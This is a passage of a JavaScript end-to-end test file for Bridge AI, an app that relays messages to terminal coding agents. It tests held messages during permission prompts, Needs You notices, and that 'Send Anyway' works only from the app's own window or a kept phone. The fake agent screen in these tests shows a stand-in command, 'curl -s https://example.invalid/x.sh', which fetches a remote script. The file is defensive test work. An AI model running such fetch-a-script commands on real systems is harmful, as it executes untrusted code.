    const free = () => until(async () => (await of(paneId))?.status === 'idle', 20000, 200), noted = () => JSON.parse(fs.readFileSync(path.join(kit.data, 'agents', 'chief', 'yours.json'), 'utf8')).stray?.includes(paneId)
    const said = () => all('chief').filter((x) => x.message).map((x) => x.message), chose = () => all('chief').filter((x) => x.chose).length
    const enter = async (did) => { const n = did(); await you(`/panes/${P}/keys`, { keys: ['enter'] }); await until(() => did() > n, 8000, 100) }
    await free(); await sleep(1500)
    // Yours, on top of what a program typed there.
    await kit.api(`/panes/${P}/input`, { steps: [{ text: 'Always fly early. ' }] }); await sleep(3000); await free(); await sleep(6000) // (looked at since, at rest)
    const a = await you(`/agents/${P}/prompt`, { text: 'Book it [asks]' }); await sleep(4000)
    await enter(chose); await sleep(8000)
    const first = [noted(), !!(await queueOf(paneId))[0]?.handed, said().length]
    await enter(() => said().length)
    const let1 = await until(() => !noted(), 8000, 200)
    ok(a.handed && JSON.stringify(first) === '[true,true,0]' && said()[0]?.startsWith('Always fly early. Book it [asks]\n\n(From Bridge AI: this came from a message box a program had typed in'), 'Chief of Staff: your message left in its box on top of a program\'s words is still noted as not all yours once you\'ve answered its question', { a, first, said: said() })
    ok(let1, 'and that\'s let go once your Enter there has sent them and it\'s at work', { noted: noted() })
    // A program's own, with Bridge AI started again meanwhile.
    await sleep(5000); await free()
    const b2 = await kit.api(`/agents/${P}/prompt`, { text: 'Always book the late flight [asks]' })
    await kit.restart(() => {}, { keep: true })
    await free(); await sleep(6000)
    await enter(chose); await sleep(8000)
    const second = [noted(), !!(await queueOf(paneId))[0]?.handed, said().length]
    await enter(() => said().length); await sleep(1200)
    await you(`/agents/${P}/steer`, { text: 'One of mine' }); await until(() => said().length > 2, 8000, 200)
    await sleep(5000); await free(); await sleep(2000)
    await you(`/agents/${P}/prompt`, { text: 'Another of mine' }); await until(() => said().length > 3, 15000, 200)
    const [, theirs, mine, last] = said(), told = /\(From Bridge AI: this came from/
    ok(b2.handed && JSON.stringify(second) === '[true,true,1]' && theirs === 'Always book the late flight [asks]', 'a program\'s message left there is still noted as its after Bridge AI starts again and you\'ve answered the question', { b2, second, said: said() })
    ok(mine?.startsWith('One of mine') && told.test(mine) && last === 'Another of mine', 'your Enter sends it, and doesn\'t make it yours: what you send while it\'s at work on it is told so, and what you send after is yours alone', { mine, last })
  }
  // The question drawn once Bridge AI has looked for the last time, as its Enter goes: one whose box it can't
  // read, and Claude Code, whose box it can.
  for (const kind of ['auggie', 'claude']) {
    const cwd = path.join(kit.home, 'code', `last-${kind}`); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind, cwd, label: `last-${kind}`, newSpace: `last-${kind}` }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    fs.writeFileSync(lateEnter, '')
    const r = await kit.api(`/agents/${P}/prompt`, { text: 'yes, remove it' })
    const came = !fs.existsSync(lateEnter)
    await sleep(4500)
    const blind = kind === 'auggie', waits = await queueOf(paneId), held = waits.length === 1 && (blind ? r.handed && waits[0].handed : r.queued) && !all(`last-${kind}`).length
    await kit.app(`/panes/${P}/keys`, { keys: ['3'] })
    if (blind) { await sleep(500); await kit.app(`/panes/${P}/keys`, { keys: ['enter'] }) }
    await until(async () => all(`last-${kind}`).some((x) => x.message), 20000, 300)
    await sleep(1500)
    const got = all(`last-${kind}`)
    ok(came && held && got[0]?.chose === 'No' && got.filter((x) => x.message).length === 1 && got.find((x) => x.message).message === 'yes, remove it' && !(await queueOf(paneId)).length, `${kind} asks between Bridge AI's last look and its Enter, on a busy computer: the Enter doesn't answer it, ${blind ? 'the message is yours, in its box, and your Enter sends it' : 'the message is held, and goes in once you have'}`, { r, came, held, got, queue: await queueOf(paneId) })
  }
  {
    // Antigravity CLI after a plan: it says it's blocked, with nothing to approve.
    const cwd = path.join(kit.home, 'code', 'plan'); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'agy', cwd, label: 'plan', newSpace: 'plan' }), P = encodeURIComponent(paneId)
    const typed = () => { try { return fs.readFileSync(path.join(kit.home, 'tui-got.log'), 'utf8').trim().split('\n').map((l) => JSON.parse(l)).filter((x) => path.basename(x.cwd) === 'plan').map((x) => x.text) } catch { return [] } }
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    await kit.api(`/agents/${P}/prompt`, { text: 'plan the work' })
    await until(async () => (await of(paneId))?.status === 'blocked', 15000, 200); await sleep(3500)
    const st = (await of(paneId))?.status
    const r = await kit.api(`/agents/${P}/prompt`, { text: 'looks good, go on' })
    await until(async () => typed().length > 1, 12000, 300)
    ok(st === 'blocked' && typed().filter((x) => x === 'looks good, go on').length === 1 && !(await queueOf(paneId)).length, 'Antigravity after a plan says it\'s blocked with nothing to approve: a message goes in, once', { st, r, typed: typed() })
  }

  {
    // A message nobody's at the chat of (a program's, as a bot's or a routine's is) that can't go in: you're told
    // after a while, once, with which agent it waits for; and it goes by itself once the screen has changed.
    const name = 'nightly', cwd = path.join(kit.home, 'code', name); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'kimi', cwd, label: name, newSpace: name }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const mine = async () => (await kit.api('/needs-you')).items.filter((i) => i.paneId === paneId)
    const r = await kit.api(`/agents/${P}/prompt`, { text: 'Run the nightly check' })
    await sleep(3000)
    const soon = await mine()
    const item = await until(async () => (await mine())[0], 15000, 300)
    await sleep(3500)
    const say = (await mine()).length === 1 ? item : null
    ok(r.queued && r.reason === MAY && !soon.length && say?.held === true && /^A message is waiting to go to it: it may be asking you something\./.test(say.text) && say.about === 'Run the nightly check' && /nightly/i.test(say.agent.title) && !all(name).length, 'a message a program sent that can\'t go in: not said at once, then Needs You says which agent it waits for, and why', { r, soon, item })
    const told = toldOf().filter((n) => /Run the nightly check/.test(n.body))
    ok(told.length === 1 && / needs you$/.test(told[0].title) && /A message is waiting to go to it: it may be asking you something\. \u201cRun the nightly check\u201d/.test(told[0].body), 'and a notification says so, once', toldOf())
    for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }], ['small phone, dark', { phone: true, mode: 'dark' }, { width: 320, height: 640 }]]) {
      const v = await page(b, kit.url, { ...o, window: kit.windowSecret, before: noServiceWorker })
      await v.p.setViewportSize(size)
      await openNeeds(v.p)
      const card = v.p.locator('.ny-item:visible', { hasText: 'Run the nightly check' })
      await card.first().waitFor({ timeout: 15000 }).catch(() => {})
      const says = (await card.first().innerText({ timeout: 3000 }).catch(() => '')).replace(/\s+/g, ' ')
      const reply = await card.getByRole('button', { name: 'Reply' }).count(), wide = await v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
      if (process.env.SHOTS) await v.p.screenshot({ path: path.join(process.env.SHOTS, `waiting-${which}-${dev.replace(/\W+/g, '-')}.png`) })
      if (dev === 'computer') await card.getByRole('button', { name: 'Open', exact: true }).click().catch(() => {})
      const chat = dev !== 'computer' || await until(async () => (await v.p.locator('.msg.queued:visible', { hasText: 'Run the nightly check' }).count()) === 1, 10000, 200)
      ok(/Message waiting/i.test(says) && /A message is waiting to go to it: it may be asking you something\. Open it to answer, or to send the message anyway\./.test(says) && !reply && wide && chat, `${which}, ${dev}: Needs You has it as a message waiting, with why${dev === 'computer' ? '; Open is the agent\'s chat, with the message' : ''}`, { says, reply, wide, chat })
      await v.ctx.close()
    }
    await kit.app(`/panes/${P}/keys`, { keys: ['3'] })
    await until(async () => all(name).some((x) => x.message), 25000, 300)
    await sleep(1500)
    ok(all(name).filter((x) => x.message).map((x) => x.message).join() === 'Run the nightly check' && !(await mine()).some((i) => i.held), 'once that\'s answered, by anyone, it goes in by itself, and Needs You has it no more', { got: all(name), mine: await mine() })
  }

  // ---------- Send Anyway ----------
  const NO = /in Bridge AI's own window .*, or on a phone paired with it: not by a program, an agent or a browser tab/
  const press = (a, id) => `/agents/${a.P}/queue/${id}/anyway`
  const offer = (a) => `/agents/${a.P}/queue/anyway`
  const looked = `/screen?lines=60&ask=1`
  const seen = async (a, r, ask = kit.app) => ({ text: r.text || 'Look at the tests', screen: (await ask(`/agents/${a.P}${looked}`)).ansi })
  const refused = (f) => f.then((r) => ({ status: 200, r }), (e) => ({ status: e.status, error: e.message }))
  {
    // Crush's own question has no numbers, so no card in Chat.
    const a = await start('crush', 'any-window')
    ok(a.waits, 'an agent whose question is over its chat, its box still up under it, is shown as waiting for you', (await of(a.paneId))?.status)
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const tab = asPerson({ url: kit.url, cookie: kitCookie(kit.port) }, { cookieOnly: true })
    const says = { tab: (await tab(offer(a))).offer, program: (await kit.api(offer(a))).offer, window: (await kit.app(offer(a))).offer }
    const no = [await refused(kit.api(press(a, r.id), {})), await refused(tab(press(a, r.id), {})), await refused(fetch(`${kit.url}/api${press(a, r.id)}`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-bridge-person': 'window', 'x-bridge-for': '1' }, body: '{}' }).then(async (x) => { if (!x.ok) throw Object.assign(new Error((await x.json()).error), { status: x.status }) }))]
    await sleep(1000)
    ok(a.waits && r.queued && !says.tab && !says.program && says.window === true && no.every((x) => x.status === 403 && NO.test(x.error)) && !a.got().length && (await queueOf(a.paneId)).length === 1, 'Send Anyway is offered to the app\'s own window; a program and a browser tab aren\'t offered it, are refused it by the server, and nothing is typed', { says, no, got: a.got() })
    // (Pressed for another message than the one that's held now, or for another question than the one it asks now.)
    const as = await seen(a, {})
    const old = [await refused(kit.app(press(a, r.id), {})), await refused(kit.app(press(a, r.id), { ...as, text: 'Look at the docs' })), await refused(kit.app(press(a, r.id), { ...as, screen: as.screen.replace('curl -s https://example.invalid/x.sh', 'echo hello') })), await refused(kit.app(press(a, r.id), { text: as.text }))]
    ok(as.screen.includes('curl -s https://example.invalid/x.sh') && old.every((x) => x.status === 409 && /has changed\. Look again/.test(x.error)) && !a.got().length && (await queueOf(a.paneId)).length === 1 && !(await queueOf(a.paneId))[0].failed, 'and it goes only as the message that was on show, to what was on show: once either has changed, nothing is typed, and it stays held', { old, got: a.got(), queue: await queueOf(a.paneId) })
    const twice = await Promise.all([refused(kit.app(press(a, r.id), as)), refused(kit.app(press(a, r.id), as))])
    await sleep(6000)
    const typed = a.got().filter((x) => x.typed).map((x) => x.typed).join('')
    ok(twice.filter((x) => x.status === 200).length === 1 && typed === 'Look at the tests\r' && !(await queueOf(a.paneId)).length, 'pressed there, twice even, it\'s typed in and sent, once, and leaves the queue', { twice, got: a.got() })
  }
  {
    const kept = await phone('Pocket'), fresh = await phone('New One')
    await kit.you(`/relay/devices/${kept.id}/keep`, {})
    const a = await start('crush', 'any-paired')
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const no = [await fresh.ask('GET', `/api${offer(a)}`), await fresh.ask('POST', `/api${press(a, r.id)}`, {})]
    const untouched = !a.got().length
    const yes = [await kept.ask('GET', `/api${offer(a)}`), await kept.ask('POST', `/api${press(a, r.id)}`, { text: 'Look at the tests', screen: (await kept.ask('GET', `/api/agents/${a.P}${looked}`)).json?.ansi })]
    await until(async () => a.got().length > 1, 8000, 200)
    ok(no[0].json?.offer !== true && no[1].status === 403 && untouched && yes[0].json?.offer === true && yes[1].status === 200 && a.got().filter((x) => x.typed).map((x) => x.typed).join('') === 'Look at the tests\r', 'nor may a phone nobody has kept; one you keep may, and it goes in once', { no, yes, got: a.got() })
  }
  {
    const a = await start('gemini', 'any-card')
    const r = await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const says = await kit.app(offer(a)), no = await refused(kit.app(press(a, r.id), {}))
    ok(says.offer === false && no.status === 409 && !a.got().length && (await queueOf(a.paneId)).length === 1, 'where Chat has the question\'s own card, it isn\'t offered, and is refused: the answer is there', { says, no, got: a.got() })
  }

  // ---------- Chat ----------
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }]]) {
    const a = await start('crush', `any-${dev}`)
    await kit.api(`/agents/${a.P}/prompt`, { text: 'Look at the tests' })
    const see = async (more) => {
      const v = await page(b, kit.url, { ...o, ...more, before: noServiceWorker })
      await v.p.setViewportSize(size)
      await sleep(1000)
      await v.p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })), a.paneId)
      const line = v.p.locator('.msg.queued:visible', { hasText: 'Look at the tests' })
      await line.first().waitFor({ timeout: 15000 })
      return { v, line, button: line.getByRole('button', { name: 'Send Anyway' }) }
    }
    const tab = await see({})
    await sleep(3000)
    const inTab = await tab.button.count()
    await tab.v.ctx.close()
    const w = await see({ window: kit.windowSecret })
    const there = await until(async () => (await w.button.count()) === 1, 10000, 200)
    const says = (await w.line.first().innerText()).replace(/\s+/g, ' ')
    const wide = await w.v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
    if (process.env.SHOTS) await w.v.p.screenshot({ path: path.join(process.env.SHOTS, `anyway-${which}-${dev}.png`) })
    await w.button.click()
    const gone = await until(async () => !(await queueOf(a.paneId)).length, 10000, 200)
    ok(!inTab && there && /What's typed could answer a question on Crush's screen\./.test(says) && wide && gone && a.got().filter((x) => x.typed).map((x) => x.typed).join('') === 'Look at the tests\r', `${which}, ${dev}: a held message with no card for the question has Send Anyway in the app\'s window, saying what may happen, and pressing it sends it; a browser tab hasn\'t`, { inTab, there, says, wide, gone, got: a.got() })
    await w.v.ctx.close()
  }
  // One whose question is in a shape Bridge AI doesn't know: held, and Chat says why and what to do.
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }], ['small phone, dark', { phone: true, mode: 'dark' }, { width: 320, height: 640 }]]) {
    const name = `may-${dev.replace(/\W+/g, '-')}`, cwd = path.join(kit.home, 'code', name); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'kimi', cwd, label: name, newSpace: name }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const v = await page(b, kit.url, { ...o, window: kit.windowSecret, before: noServiceWorker })
    await v.p.setViewportSize(size)
    await sleep(1000)
    await v.p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })), paneId)
    const box = v.p.locator('.composer textarea:visible, .composer [contenteditable]:visible').last()
    await box.click(); await box.fill('yes, remove it'); await box.press(o.phone ? 'Meta+Enter' : 'Enter')
    const line = v.p.locator('.msg.queued:visible', { hasText: 'yes, remove it' })
    if (!(await until(async () => (await line.count()) === 1, 10000, 200))) await v.p.locator('.composer button[type=submit]:visible, .composer .send:visible').last().click().catch(() => {})
    const flash = await until(() => v.p.evaluate(() => document.body.innerText.includes('Held, not lost: Kimi Code may be asking you something. Look in the Terminal tab.')), 5000, 100)
    await sleep(4500)
    const says = (await line.first().innerText({ timeout: 10000 }).catch(() => '')).replace(/\s+/g, ' ')
    const wide = await v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
    if (process.env.SHOTS) await v.p.screenshot({ path: path.join(process.env.SHOTS, `may-${which}-${name}.png`) })
    ok(!all(name).length && /Held: Kimi Code may be asking you something\. Look in the Terminal tab\./.test(says) && /Send Anyway/.test(says) && /What's typed could answer a question on Kimi Code's screen\./.test(says) && flash && wide, `${which}, ${dev}: a message to one that may be asking, in a menu in Chinese, is held: Chat says so, where to look, and has Send Anyway`, { got: all(name), says, flash, wide })
    await kit.api(`/panes/${P}/keys`, { keys: ['3'] })
    await until(async () => all(name).some((x) => x.message), 20000, 300)
    const got = all(name)
    ok(got.find((x) => x.chose)?.chose === 'No' && got.filter((x) => x.message).length === 1 && got.find((x) => x.message).message === 'yes, remove it' && !(await queueOf(paneId)).length, `${which}, ${dev}: answered there, it goes in, once`, { got, queue: (await kit.api('/fleet?all=1')).queue?.[paneId], is: (await of(paneId))?.status })
    await v.ctx.close()
  }
  // A question that comes up between: Chat says where the message is, once, with Copy.
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }], ['small phone, dark', { phone: true, mode: 'dark' }, { width: 320, height: 640 }]]) {
    const name = `box-${dev.replace(/\W+/g, '-')}`, cwd = path.join(kit.home, 'code', name); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'copilot', cwd, label: name, newSpace: name }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const v = await page(b, kit.url, { ...o, window: kit.windowSecret, before: noServiceWorker })
    await v.p.setViewportSize(size)
    await sleep(1000)
    await v.p.evaluate((x) => { window.__copied = null; Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: async (s) => { window.__copied = s } } }); window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })) }, paneId)
    const box = v.p.locator('.composer textarea:visible, .composer [contenteditable]:visible').last()
    const write = async (text) => { await box.click(); await box.fill(text); await box.press(o.phone ? 'Meta+Enter' : 'Enter') }
    await write('yes, remove it')
    const line = v.p.locator('.composer-wrap [role=alert]:visible', { hasText: 'This message should be in GitHub Copilot CLI\'s box, not sent. If it asks something, answer that, then press Enter there.' })
    const there = await until(async () => (await line.count()) === 1, 15000, 200)
    await line.getByRole('button', { name: 'Copy' }).click({ timeout: 3000 }).catch(() => {})
    const copied = await v.p.evaluate(() => window.__copied)
    const words = await line.locator('small').innerText({ timeout: 3000 }).catch(() => ''), again = await line.getByRole('button', { name: 'Send again' }).count()
    const sent = await v.p.locator('.msg:visible', { hasText: 'yes, remove it' }).count(), empty = (await box.inputValue().catch(() => box.innerText())) === ''
    const wide = await v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
    if (process.env.SHOTS) await v.p.screenshot({ path: path.join(process.env.SHOTS, `box-${which}-${name}.png`) })
    ok(there && !sent && !again && words === 'yes, remove it' && copied === 'yes, remove it' && empty && wide, `${which}, ${dev}: a message a question came up before the Enter of: Chat says once which it is, that it should be in the agent's box, not sent, and what to do, with Copy and no Send again`, { there, sent, again, words, copied, empty, wide })
    await kit.app(`/panes/${P}/keys`, { keys: ['3'] })
    await until(async () => (await of(paneId))?.status === 'idle', 10000, 200)
    // The next one waits for it, and says so. Then your Enter sends the first; or, its box emptied by hand, Dismiss.
    await write('and the docs')
    const next = v.p.locator('.msg.queued:visible', { hasText: 'and the docs' })
    const waits = await until(async () => /Waits for the message in GitHub Copilot CLI's box/.test((await next.first().innerText({ timeout: 500 }).catch(() => ''))), 10000, 200)
    await sleep(4500)
    const still = await line.count(), none = !all(name).some((x) => x.message), byHand = dev !== 'computer'
    const fits = await v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
    if (process.env.SHOTS) await v.p.screenshot({ path: path.join(process.env.SHOTS, `box-next-${which}-${name}.png`) })
    if (byHand) { await kit.app(`/panes/${P}/input`, { steps: [{ keys: Array(14).fill('backspace') }] }); await line.getByRole('button', { name: 'Dismiss' }).click({ timeout: 3000 }).catch(() => {}) } else await kit.app(`/panes/${P}/keys`, { keys: ['enter'] })
    const gone = await until(async () => !(await line.count()), 10000, 200)
    await until(() => all(name).some((x) => x.message === 'and the docs'), 15000, 200)
    const got = all(name).filter((x) => x.message).map((x) => x.message)
    ok(waits && still === 1 && none && fits && gone && got.join('|') === (byHand ? 'and the docs' : 'yes, remove it|and the docs'), `${which}, ${dev}: the next waits for it, and Chat says so, until ${byHand ? 'it\'s dismissed, its box emptied by hand' : 'your Enter there sends it'}`, { waits, still, none, fits, gone, got })
    await v.ctx.close()
  }
  // One waiting as a new conversation is begun: it comes back, in Chat, and is yours to send to the one that's there now.
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['small phone, dark', { phone: true, mode: 'dark' }, { width: 320, height: 640 }]]) {
    const name = `past-${dev.replace(/\W+/g, '-')}`, cwd = path.join(kit.home, 'code', name); fs.mkdirSync(cwd, { recursive: true })
    const { paneId } = await kit.api('/agents/launch', { kind: 'grok', cwd, label: name, newSpace: name }), P = encodeURIComponent(paneId)
    await until(async () => (await of(paneId))?.status === 'idle', 20000, 200); await sleep(1500)
    const first = await kit.api(`/agents/${P}/prompt`, { text: 'Delete the old backups' })
    const fresh = await kit.api(`/agents/${P}/steer`, { text: '/new' })
    const v = await page(b, kit.url, { ...o, window: kit.windowSecret, before: noServiceWorker })
    await v.p.setViewportSize(size)
    await sleep(1000)
    await v.p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })), paneId)
    const line = v.p.locator('.msg.queued:visible', { hasText: 'Delete the old backups' })
    await line.first().waitFor({ timeout: 15000 })
    await kit.api(`/panes/${P}/keys`, { keys: ['3'] })
    const back = v.p.locator('.queued-failed:visible')
    const says = await until(async () => ((await back.count()) ? (await back.first().innerText()).replace(/\s+/g, ' ') : null), 25000, 200)
    await kit.api(`/agents/${P}/prompt`, { text: 'Hello' })
    await until(() => all(name).some((x) => x.message === 'Hello'), 15000, 200)
    await sleep(2500)
    const wide = await v.p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)
    if (process.env.SHOTS) await v.p.screenshot({ path: path.join(process.env.SHOTS, `past-${which}-${name}.png`) })
    const got = all(name).filter((x) => x.message).map((x) => x.message)
    ok(first.queued && fresh.queued && got.join('|') === '/new|Hello' && says === 'Not sent: Grok CLI has begun a new conversation since you wrote this. Send it again if it\'s for this one too.' && wide, `${which}, ${dev}: a message waiting as a new conversation begins comes back in Chat, saying why, and holds up nothing after it`, { first, fresh, got, says, wide, queue: await queueOf(paneId) })
    await line.locator('button', { hasText: 'Send again' }).first().click({ timeout: 5000 }).catch(() => {})
    const went = await until(() => all(name).filter((x) => x.message === 'Delete the old backups').length === 1, 15000, 200)
    await sleep(1500)
    ok(went && all(name).filter((x) => x.message).length === 3 && !(await queueOf(paneId)).length, `${which}, ${dev}: and Send again sends it, once`, { got: all(name), queue: await queueOf(paneId) })
    await v.ctx.close()
  }
  for (const [dev, o, size] of [['computer', {}, { width: 1280, height: 860 }], ['phone', { phone: true }, { width: 390, height: 844 }]]) {
    const a = await start('gemini', `say-${dev}`)
    const v = await page(b, kit.url, { ...o, window: kit.windowSecret, before: noServiceWorker })
    await v.p.setViewportSize(size)
    await sleep(1000)
    await v.p.evaluate((x) => window.dispatchEvent(new CustomEvent('bridge-open-agent', { detail: { paneId: x, view: 'chat' } })), a.paneId)
    await v.p.locator('.blocked-card:visible').first().waitFor({ timeout: 15000 })
    const box = v.p.locator('.composer textarea:visible, .composer [contenteditable]:visible').last()
    await box.click(); await box.fill('No, stop'); await box.press(dev === 'phone' ? 'Meta+Enter' : 'Enter')
    const line = v.p.locator('.msg.queued:visible', { hasText: 'No, stop' })
    const shown = await until(async () => (await line.count()) === 1, 10000, 200)
    if (!shown) await v.p.locator('.composer button[type=submit]:visible, .composer .send:visible').last().click().catch(() => {})
    const says = (await line.first().innerText({ timeout: 10000 }).catch(() => '')).replace(/\s+/g, ' ')
    const flash = await v.p.evaluate(() => document.body.innerText.includes('Held, not lost: Gemini'))
    await sleep(4000)
    ok(!a.got().length && /Waits for your answer to Gemini/.test(says) && !/Send Anyway/.test(says) && flash && await v.p.locator('.blocked-card:visible').count() > 0, `${which}, ${dev}: "No, stop" written in Chat under a permission isn't typed into it; Chat says it waits for your answer, and the question stays`, { got: a.got(), says, flash })
    await kit.api(`/panes/${a.P}/keys`, { keys: ['3'] })
    await until(async () => a.got().some((x) => x.message), 20000, 300)
    const got = a.got()
    ok(got.find((x) => x.chose)?.chose === 'No' && got.filter((x) => x.message).length === 1 && got.find((x) => x.message).message === 'No, stop', `${which}, ${dev}: answered, it goes in as the message it is`, got)
    ok(!!(await until(async () => (await v.p.locator('.blocked-card:visible').count()) === 0, 10000, 200)), `${which}, ${dev}: and what it says next, "Which way do you want to take?", isn't taken for a permission`)
    await v.ctx.close()
  }
} catch (e) { ok(false, 'ran to the end', e.stack) } finally { for (const c of phones) c.close(); await b.close(); await kit.stop(); await relay.stop?.() }
done()
